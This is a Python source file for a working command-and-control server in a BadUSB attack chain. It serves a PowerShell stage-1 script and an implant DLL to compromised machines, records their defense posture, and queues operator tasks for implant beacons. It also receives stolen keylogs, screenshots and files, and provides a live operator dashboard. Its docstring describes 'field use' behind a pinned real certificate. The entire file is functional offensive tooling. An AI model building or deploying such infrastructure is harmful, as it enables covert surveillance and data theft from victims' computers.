#!/usr/bin/env python3
"""
BadUSB C2 server — Python stdlib only.

Endpoints:
  GET  /s1.ps1        -> stage-1 gatekeeper (staging/s1.ps1)
  GET  /implant.bin   -> compiled implant DLL bytes (implant/implant.dll if present)
  POST /posture       -> target defense posture report from s1.ps1
  POST /beacon        -> implant heartbeat; returns queued tasks for that host
  POST /upload        -> capture upload (keylog/screenshot/file), stored to disk
  GET  /dashboard     -> live operator dashboard

Run:
  python c2/server.py --port 8443 [--tls] [--host 0.0.0.0]

With --tls, a self-signed cert is auto-generated via openssl if missing
(lab use). For field use put this behind Caddy/nginx with a real Let's
Encrypt cert and pin it client-side (see README).
"""
import argparse
import base64
import datetime as dt
import html
import json
import os
import ssl
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.dirname(os.path.abspath(__file__))
STAGING_DIR = os.path.normpath(os.path.join(ROOT, "..", "staging"))
IMPLANT_BIN = os.path.normpath(os.path.join(ROOT, "..", "implant", "implant.dll"))
DATA_DIR = os.path.join(ROOT, "data")
UPLOADS_DIR = os.path.join(DATA_DIR, "uploads")

HOSTS_FILE = os.path.join(DATA_DIR, "hosts.json")
POSTURE_LOG = os.path.join(DATA_DIR, "posture.log")
TASKS_DIR = os.path.join(DATA_DIR, "tasks")

_lock = threading.Lock()


def _now():
    return dt.datetime.now().isoformat(timespec="seconds")


def _ensure_dirs():
    for d in (DATA_DIR, UPLOADS_DIR, TASKS_DIR):
        os.makedirs(d, exist_ok=True)


def _load_hosts():
    try:
        with open(HOSTS_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def _save_hosts(hosts):
    tmp = HOSTS_FILE + ".tmp"
    with open(tmp, "w", encoding="utf-8") as f:
        json.dump(hosts, f, indent=1)
    os.replace(tmp, HOSTS_FILE)


class C2(BaseHTTPRequestHandler):
    server_version = "c2/1.0"

    # ---------- helpers ----------
    def _send(self, code, body, ctype="application/json"):
        if isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        try:
            self.wfile.write(body)
        except BrokenPipeError:
            pass

    def _json(self, obj, code=200):
        self._send(code, json.dumps(obj))

    def _read_body(self):
        n = int(self.headers.get("Content-Length") or 0)
        return self.rfile.read(n) if n else b""

    # ---------- routes ----------
    def do_GET(self):
        p = self.path.split("?")[0]
        if p == "/s1.ps1":
            f = os.path.join(STAGING_DIR, "s1.ps1")
            try:
                with open(f, "rb") as fh:
                    return self._send(200, fh.read(), "text/plain; charset=utf-8")
            except FileNotFoundError:
                return self._json({"error": "staging/s1.ps1 missing"}, 404)
        if p == "/implant.bin":
            try:
                with open(IMPLANT_BIN, "rb") as fh:
                    return self._send(200, fh.read(), "application/octet-stream")
            except FileNotFoundError:
                return self._json({"error": "implant.dll not built yet"}, 404)
        if p == "/dashboard":
            return self._dashboard()
        if p in ("/", "/health"):
            return self._json({"ok": True, "time": _now()})
        self._json({"error": "not found"}, 404)

    def do_POST(self):
        p = self.path.split("?")[0]
        raw = self._read_body()
        try:
            body = json.loads(raw.decode("utf-8") or "{}")
        except Exception:
            return self._json({"error": "bad json"}, 400)

        if p == "/posture":
            rec = dict(body)
            rec["ts"] = _now()
            with _lock:
                with open(POSTURE_LOG, "a", encoding="utf-8") as f:
                    f.write(json.dumps(rec) + "\n")
            print(f"[posture] {rec.get('id','?')}: lang={rec.get('lang')} "
                  f"admin={rec.get('admin')} hvci={rec.get('hvci')} asr_rules={rec.get('asr')}")
            return self._json({"ok": True})

        if p == "/beacon":
            host_id = str(body.get("id", "?"))[:128]
            with _lock:
                hosts = _load_hosts()
                h = hosts.setdefault(host_id, {"first_seen": _now(), "uploads": 0})
                h["last_beacon"] = _now()
                h["seq"] = body.get("seq", 0)
                # drain task queue for this host
                tf = os.path.join(TASKS_DIR, host_id + ".jsonl")
                tasks = []
                if os.path.exists(tf):
                    with open(tf, "r", encoding="utf-8") as f:
                        tasks = [json.loads(l) for l in f if l.strip()]
                    os.remove(tf)
                _save_hosts(hosts)
            print(f"[beacon] {host_id} seq={body.get('seq')} tasks={len(tasks)}")
            return self._json({"ok": True, "tasks": tasks})

        if p == "/upload":
            host_id = str(body.get("id", "?"))[:128]
            kind = str(body.get("type", "data"))[:32]
            data_b64 = body.get("data_b64", "")
            name = str(body.get("name", ""))[:120] or None
            try:
                payload = base64.b64decode(data_b64) if data_b64 else b""
            except Exception:
                return self._json({"error": "bad base64"}, 400)
            ts = dt.datetime.now().strftime("%Y%m%d_%H%M%S")
            ext = {"screenshot": ".jpg", "keylog": ".txt", "file": ""}.get(kind, ".bin")
            if name:
                safe_name = os.path.basename(name).replace("\\", "_")[:80]
                fname = f"{ts}_{kind}_{safe_name}{ext}"
            else:
                fname = f"{ts}_{kind}{ext}"
            with _lock:
                with open(os.path.join(UPLOADS_DIR, fname), "wb") as f:
                    f.write(payload)
                hosts = _load_hosts()
                h = hosts.setdefault(host_id, {"first_seen": _now(), "uploads": 0})
                h["last_upload"] = _now()
                h["uploads"] = h.get("uploads", 0) + 1
                _save_hosts(hosts)
            print(f"[upload] {host_id} {kind} {len(payload)} bytes -> {fname}")
            return self._json({"ok": True, "stored": fname})

        if p == "/cmd":
            # operator pushes a task to a host's queue: {"id":..., "task": {...}}
            host_id = str(body.get("id", ""))[:128]
            task = body.get("task")
            if not host_id or not isinstance(task, dict):
                return self._json({"error": "need id + task"}, 400)
            with _lock:
                with open(os.path.join(TASKS_DIR, host_id + ".jsonl"), "a", encoding="utf-8") as f:
                    f.write(json.dumps(task) + "\n")
            print(f"[cmd] queued {task.get('t')} for {host_id}")
            return self._json({"ok": True})

        self._json({"error": "not found"}, 404)

    # ---------- dashboard ----------
    def _dashboard(self):
        hosts = _load_hosts()
        rows = []
        for hid, h in sorted(hosts.items(), key=lambda kv: kv[1].get("last_beacon", ""), reverse=True):
            rows.append(
                "<tr><td>{}</td><td>{}</td><td>{}</td><td>{}</td></tr>".format(
                    html.escape(hid),
                    html.escape(str(h.get("first_seen", ""))),
                    html.escape(str(h.get("last_beacon", "never"))),
                    h.get("uploads", 0),
                )
            )
        uploads = []
        if os.path.isdir(UPLOADS_DIR):
            for fn in sorted(os.listdir(UPLOADS_DIR), reverse=True)[:50]:
                sz = os.path.getsize(os.path.join(UPLOADS_DIR, fn))
                uploads.append(f"<li>{html.escape(fn)} ({sz} bytes)</li>")
        posture_lines = []
        if os.path.exists(POSTURE_LOG):
            with open(POSTURE_LOG, "r", encoding="utf-8") as f:
                for line in f.readlines()[-20:]:
                    posture_lines.append("<pre>" + html.escape(line.strip()) + "</pre>")

        page = f"""<!doctype html><html><head><meta charset="utf-8">
<meta http-equiv="refresh" content="5"><title>BadUSB C2</title>
<style>body{{font-family:Consolas,monospace;background:#111;color:#ddd;margin:24px}}
h1{{color:#7fd}}table{{border-collapse:collapse;width:100%}}td,th{{border:1px solid #333;
padding:6px 10px;text-align:left;font-size:13px}}pre{{background:#1a1a1a;padding:8px;
overflow-x:auto;font-size:12px}}</style></head><body>
<h1>BadUSB C2 — {_now()}</h1>
<h2>Hosts</h2><table><tr><th>id</th><th>first seen</th><th>last beacon</th><th>uploads</th></tr>
{''.join(rows) or '<tr><td colspan=4>(none yet)</td></tr>'}</table>
<h2>Posture reports (latest 20)</h2>{''.join(posture_lines) or '(none yet)'}
<h2>Uploads (latest 50)</h2><ul>{''.join(uploads) or '<li>(none)</li>'}</ul>
<p style="color:#666">Queue a task: <code>curl -X POST localhost:{self.server.server_port}/cmd
-d '{{"id":"&lt;host&gt;","task":{{"t":"screenshot"}}}}'</code></p>
</body></html>"""
        self._send(200, page, "text/html; charset=utf-8")

    def log_message(self, fmt, *args):  # quieter logs
        pass


def make_tls_context(port):
    cert = os.path.join(DATA_DIR, "cert.pem")
    key = os.path.join(DATA_DIR, "key.pem")
    if not (os.path.exists(cert) and os.path.exists(key)):
        print("[tls] generating self-signed cert via openssl ...")
        subprocess.run(
            ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
             "-keyout", key, "-out", cert, "-days", "365",
             "-subj", f"/CN=127.0.0.1"],
            check=True, capture_output=True)
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(cert, key)
    return ctx


def main():
    try:
        sys.stdout.reconfigure(line_buffering=True)
    except Exception:
        pass
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8443)
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--tls", action="store_true", help="serve HTTPS with auto self-signed cert (lab)")
    args = ap.parse_args()

    _ensure_dirs()
    httpd = ThreadingHTTPServer((args.host, args.port), C2)
    if args.tls:
        httpd.socket = make_tls_context(args.port).wrap_socket(httpd.socket, server_side=True)
        scheme = "https"
    else:
        scheme = "http"
    print(f"[c2] listening on {scheme}://{args.host}:{args.port}")
    print(f"[c2] dashboard:  {scheme}://127.0.0.1:{args.port}/dashboard")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
